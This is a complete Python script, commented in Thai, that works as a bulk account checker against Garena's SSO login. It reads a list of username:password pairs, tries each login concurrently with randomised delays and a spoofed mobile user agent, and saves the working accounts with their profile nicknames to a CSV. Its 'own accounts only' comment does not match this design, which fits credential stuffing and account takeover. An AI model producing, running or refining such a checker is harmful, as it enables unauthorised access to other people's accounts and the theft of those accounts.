# LiteBot.py — Garena SSO checker (HTTP) สำหรับ Termux/มือถือ
# ใช้กับ "บัญชีของคุณเอง" เท่านั้น
import asyncio, csv, os, time, random
from pathlib import Path
from typing import List, Tuple, Optional, Dict, Set

import httpx
from bs4 import BeautifulSoup
import yaml
from tqdm.asyncio import tqdm_asyncio

DEFAULT_CONF = {
    "login_url": "https://sso.garena.com/universal/login?locale=th",
    "profile_urls": ["https://account.garena.com/profile", "https://account.garena.com/"],
    "timeout_s": 20,
    "concurrency": 5,
    "pause_between": 0.5,
    "jitter_range": [0.1, 0.3],
    "user_agent": "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122 Mobile Safari/537.36",
    "resumable": True,
}

WORKING_CSV = "results/working.csv"
FAILED_CSV  = "results/failed.csv"
LOG_FILE    = "logs/log.txt"

FAIL_WORDS = ["invalid","incorrect","wrong","error","failed","try again","ไม่ถูกต้อง","ล้มเหลว","ผิดพลาด","ไม่สำเร็จ","กรอก"]
CANDIDATE_USER_FIELDS = ["username","email","login"]
CANDIDATE_PASS_FIELDS = ["password","pass","pwd"]

def log(msg:str):
    Path("logs").mkdir(parents=True, exist_ok=True)
    from time import strftime
    line = f"[{strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
    print(line)
    with open(LOG_FILE, "a", encoding="utf-8") as f: f.write(line+"\n")

def load_conf()->Dict:
    conf = DEFAULT_CONF.copy()
    if os.path.exists("config.yaml"):
        with open("config.yaml","r",encoding="utf-8") as f:
            conf.update(yaml.safe_load(f) or {})
    return conf

def wait_for_any_txt()->str:
    print("\n=== กรุณาพิมพ์ชื่อไฟล์ .txt (เช่น accounts.txt) หรือลาก path มาแล้วกด Enter ===")
    while True:
        path = input("ไฟล์: ").strip().strip('"').strip("'")
        if os.path.exists(path) and path.lower().endswith(".txt"):
            return path
        print("❌ ไม่พบไฟล์ .txt ที่ระบุ ลองใหม่...")

def read_credentials(path:str)->List[Tuple[str,str]]:
    out, seen = [], set()
    with open(path,"r",encoding="utf-8") as f:
        for line in f:
            s=line.strip()
            if not s or ":" not in s: continue
            u,p = s.split(":",1)
            k=f"{u.strip()}:{p.strip()}"
            if k in seen: continue
            seen.add(k)
            out.append((u.strip(), p.strip()))
    return out

def load_done_sets(resumable:bool)->Tuple[Set[str],Set[str]]:
    good,bad=set(),set()
    if resumable and os.path.exists(WORKING_CSV):
        with open(WORKING_CSV,"r",encoding="utf-8") as f:
            for i,row in enumerate(csv.reader(f)):
                if i==0: continue
                if row and row[0]: good.add(row[0])
    if resumable and os.path.exists(FAILED_CSV):
        with open(FAILED_CSV,"r",encoding="utf-8") as f:
            for i,row in enumerate(csv.reader(f)):
                if i==0: continue
                if row and row[0]: bad.add(row[0])
    return good,bad

def first_or_none(d:Dict, keys)->Optional[str]:
    for k in keys:
        if k in d and d[k]:
            return k
    return None

def parse_hidden_fields(html:str)->Dict[str,str]:
    soup = BeautifulSoup(html, "html.parser")
    data = {}
    for inp in soup.select("input[type=hidden]"):
        name = inp.get("name"); val = inp.get("value","")
        if name: data[name]=val
    return data

def page_has_fail(html:str)->bool:
    low = html.lower()
    return any(w in low for w in FAIL_WORDS)

async def try_login_and_get_nick(client:httpx.AsyncClient, conf:Dict, user:str, pwd:str)->Tuple[Optional[str],str]:
    r = await client.get(conf["login_url"])
    hidden = parse_hidden_fields(r.text)

    payload = hidden.copy()
    ukey = first_or_none(payload, CANDIDATE_USER_FIELDS) or CANDIDATE_USER_FIELDS[0]
    pkey = first_or_none(payload, CANDIDATE_PASS_FIELDS) or CANDIDATE_PASS_FIELDS[0]
    payload[ukey] = user; payload[pkey] = pwd
    if "remember" not in payload: payload["remember"] = "on"

    r2 = await client.post(conf["login_url"], data=payload, headers={
        "Origin":"https://sso.garena.com","Referer":conf["login_url"]}, follow_redirects=True)

    if page_has_fail(r2.text):
        return None, "login_fail:keyword"

    nickname = None
    for url in conf["profile_urls"]:
        try:
            rp = await client.get(url)
            soup = BeautifulSoup(rp.text, "html.parser")
            for css in ['[data-testid="display-name"]','input[name="displayName"]','.profile-name','.user-name','.nickname','h1','h2','span.user-name']:
                el = soup.select_one(css)
                if not el: continue
                val = el.get("value") if el.name=="input" else el.get_text(" ",strip=True)
                if val and 1 <= len(val) <= 120:
                    nickname = val; break
            if nickname: break
        except: pass

    if not nickname:
        return None, "no_nickname_selector_or_not_logged_in"

    return nickname, "ok"

async def worker(sem:asyncio.Semaphore, conf:Dict, job, results:list):
    user, pwd = job
    async with sem:
        headers = {
            "User-Agent": conf["user_agent"],
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        }
        async with httpx.AsyncClient(http2=True, headers=headers, timeout=conf["timeout_s"], follow_redirects=True) as client:
            nick, reason = await try_login_and_get_nick(client, conf, user, pwd)
        results.append((user, nick, reason))
        base = float(conf.get("pause_between",0.5))
        a,b = conf.get("jitter_range",[0.1,0.3])
        await asyncio.sleep(base + random.uniform(a,b))

async def main():
    conf = load_conf()
    Path("results").mkdir(parents=True, exist_ok=True)
    Path("logs").mkdir(parents=True, exist_ok=True)
    if not (conf.get("resumable") and os.path.exists(WORKING_CSV)):
        with open(WORKING_CSV,"w",newline="",encoding="utf-8") as f:
            csv.writer(f).writerow(["username","nickname"])
    if not (conf.get("resumable") and os.path.exists(FAILED_CSV)):
        with open(FAILED_CSV,"w",newline="",encoding="utf-8") as f:
            csv.writer(f).writerow(["username","reason"])

    creds_path = wait_for_any_txt()
    creds = read_credentials(creds_path)

    done_ok, done_ng = load_done_sets(resumable=bool(conf.get("resumable", True)))
    todo = [(u,p) for (u,p) in creds if u not in done_ok and u not in done_ng]
    if not todo:
        log("ไม่มีงานค้างให้ทำ"); return

    sem = asyncio.Semaphore(int(conf.get("concurrency",5)))
    results = []
    tasks = [asyncio.create_task(worker(sem, conf, job, results)) for job in todo]
    await tqdm_asyncio.gather(*tasks)

    ok=0; ng=0
    with open(WORKING_CSV,"a",newline="",encoding="utf-8") as wf, \
         open(FAILED_CSV,"a",newline="",encoding="utf-8") as ff:
        w_ok = csv.writer(wf); w_ng = csv.writer(ff)
        for u, nick, reason in results:
            if nick:
                w_ok.writerow([u, nick]); ok += 1
            else:
                w_ng.writerow([u, reason]); ng += 1
    log(f"SUMMARY ok={ok} fail={ng} total={len(results)}")

if __name__ == "__main__":
    asyncio.run(main())
